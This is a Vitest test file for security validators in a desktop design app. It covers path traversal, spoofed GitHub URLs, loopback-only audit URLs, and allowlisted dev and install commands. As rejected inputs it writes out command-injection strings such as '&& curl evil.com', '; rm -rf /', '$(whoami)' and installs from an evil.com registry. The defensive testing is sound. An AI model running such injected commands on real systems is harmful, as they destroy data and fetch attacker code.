import { describe, expect, it } from 'vitest'
import { isAllowedLibraryInstallCommand } from '../shared/ecosystemLibraries'
import {
  isAllowedGitHubDownloadUrl,
  isAllowedGitHubReleaseUrl,
  isAllowedKitPackUrl,
  isAllowedVisualAuditUrl,
  isSafeDevCommand,
  isSafeProjectId,
  tokenizeCommand
} from './security'

describe('main process security validators', () => {
  it('validates safe project IDs and rejects path traversal', () => {
    expect(isSafeProjectId('project-123_abc')).toBe(true)
    expect(isSafeProjectId('..')).toBe(false)
    expect(isSafeProjectId('../secret')).toBe(false)
    expect(isSafeProjectId('foo/bar')).toBe(false)
    expect(isSafeProjectId('')).toBe(false)
  })

  it('strictly validates GitHub release and download URLs against hostname spoofing', () => {
    expect(isAllowedGitHubReleaseUrl('https://github.com/LukaG712/OrtheseDesign/releases/tag/v0.1.3')).toBe(true)
    expect(isAllowedGitHubReleaseUrl('https://github.com/LukaG712/Frontwork/releases/tag/v0.1.3')).toBe(true)
    expect(isAllowedGitHubReleaseUrl('https://github.com.evil.com/LukaG712/OrtheseDesign/releases')).toBe(false)
    expect(isAllowedGitHubReleaseUrl('http://github.com/LukaG712/OrtheseDesign/releases')).toBe(false)
    expect(isAllowedGitHubReleaseUrl('https://github.com/other/repo/releases')).toBe(false)

    expect(isAllowedGitHubDownloadUrl('https://github.com/LukaG712/OrtheseDesign/releases/download/v0.2.0/Orthese.Design-0.2.0-x64-setup.exe')).toBe(true)
    expect(isAllowedGitHubDownloadUrl('https://github.com/LukaG712/OrtheseDesign/releases/tag/v0.2.0')).toBe(false)
    expect(isAllowedGitHubDownloadUrl('https://github.com/LukaG712/OrtheseDesign/archive/refs/tags/v0.2.0.zip')).toBe(false)
  })

  it('strictly validates Kit Registry pack URLs', () => {
    expect(isAllowedKitPackUrl('https://raw.githubusercontent.com/LukaG712/OrtheseDesign/main/kits/frontwork-studio.frontwork-kit.json')).toBe(true)
    expect(isAllowedKitPackUrl('https://raw.githubusercontent.com.evil.com/LukaG712/kit.json')).toBe(false)
    expect(isAllowedKitPackUrl('https://raw.githubusercontent.com/LukaG712/OrtheseDesign/main/script.sh')).toBe(false)
  })

  it('limits visual-audit requests to packaged assets and loopback origins', () => {
    expect(isAllowedVisualAuditUrl('file:///app/index.html')).toBe(true)
    expect(isAllowedVisualAuditUrl('frontwork-asset://project/image.png')).toBe(true)
    expect(isAllowedVisualAuditUrl('http://localhost:5173/')).toBe(true)
    expect(isAllowedVisualAuditUrl('https://127.0.0.1:8443/')).toBe(true)
    expect(isAllowedVisualAuditUrl('ws://[::1]:5173/')).toBe(true)
    expect(isAllowedVisualAuditUrl('https://fonts.googleapis.com/css')).toBe(false)
    expect(isAllowedVisualAuditUrl('http://localhost.example.com/')).toBe(false)
    expect(isAllowedVisualAuditUrl('http://user:pass@localhost/')).toBe(false)
    expect(isAllowedVisualAuditUrl('ftp://localhost/file')).toBe(false)
  })

  it('blocks shell metacharacters, env expansion, and quotes in development commands and tokenizes safely', () => {
    expect(isSafeDevCommand('npm run dev')).toBe(true)
    expect(isSafeDevCommand('pnpm dev --port 5173')).toBe(true)
    expect(isSafeDevCommand('npm run dev && curl evil.com')).toBe(false)
    expect(isSafeDevCommand('npm run dev; rm -rf /')).toBe(false)
    expect(isSafeDevCommand('npm run dev $(whoami)')).toBe(false)
    expect(isSafeDevCommand('npm run dev %COMSPEC%')).toBe(false)
    expect(isSafeDevCommand('npm run dev ^& calc')).toBe(false)
    expect(isSafeDevCommand('npm run dev !VAR!')).toBe(false)

    expect(tokenizeCommand('npm run dev --port 5173')).toEqual({
      executable: 'npm',
      args: ['run', 'dev', '--port', '5173']
    })
    expect(tokenizeCommand('npx -y shadcn@latest add "https://magicui.design/r/marquee"')).toEqual({
      executable: 'npx',
      args: ['-y', 'shadcn@latest', 'add', 'https://magicui.design/r/marquee']
    })
    expect(tokenizeCommand('npm run "unterminated')).toBeNull()
    expect(tokenizeCommand('')).toBeNull()
  })

  it('restricts library and skill install commands to curated commands and plain npm packages', () => {
    expect(isAllowedLibraryInstallCommand('npm install vaul')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npm install @radix-ui/react-dialog @radix-ui/react-tabs')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y transitions-dev@latest add 3d-tilt')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y shadcn@latest add "https://ui.aceternity.com/registry/bento-grid.json"')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y skills add LukaG712/OrtheseDesign')).toBe(true)

    expect(isAllowedLibraryInstallCommand('npm install --registry=http://evil.com foo')).toBe(false)
    expect(isAllowedLibraryInstallCommand('npx -y shadcn@latest add "https://evil.com/pwn.json"')).toBe(false)
    expect(isAllowedLibraryInstallCommand('npx -y skills add attacker/evil-skill')).toBe(false)
    expect(isAllowedLibraryInstallCommand('npm install vaul %COMSPEC%')).toBe(false)
    expect(isAllowedLibraryInstallCommand('npm install vaul ^& whoami')).toBe(false)
  })
})
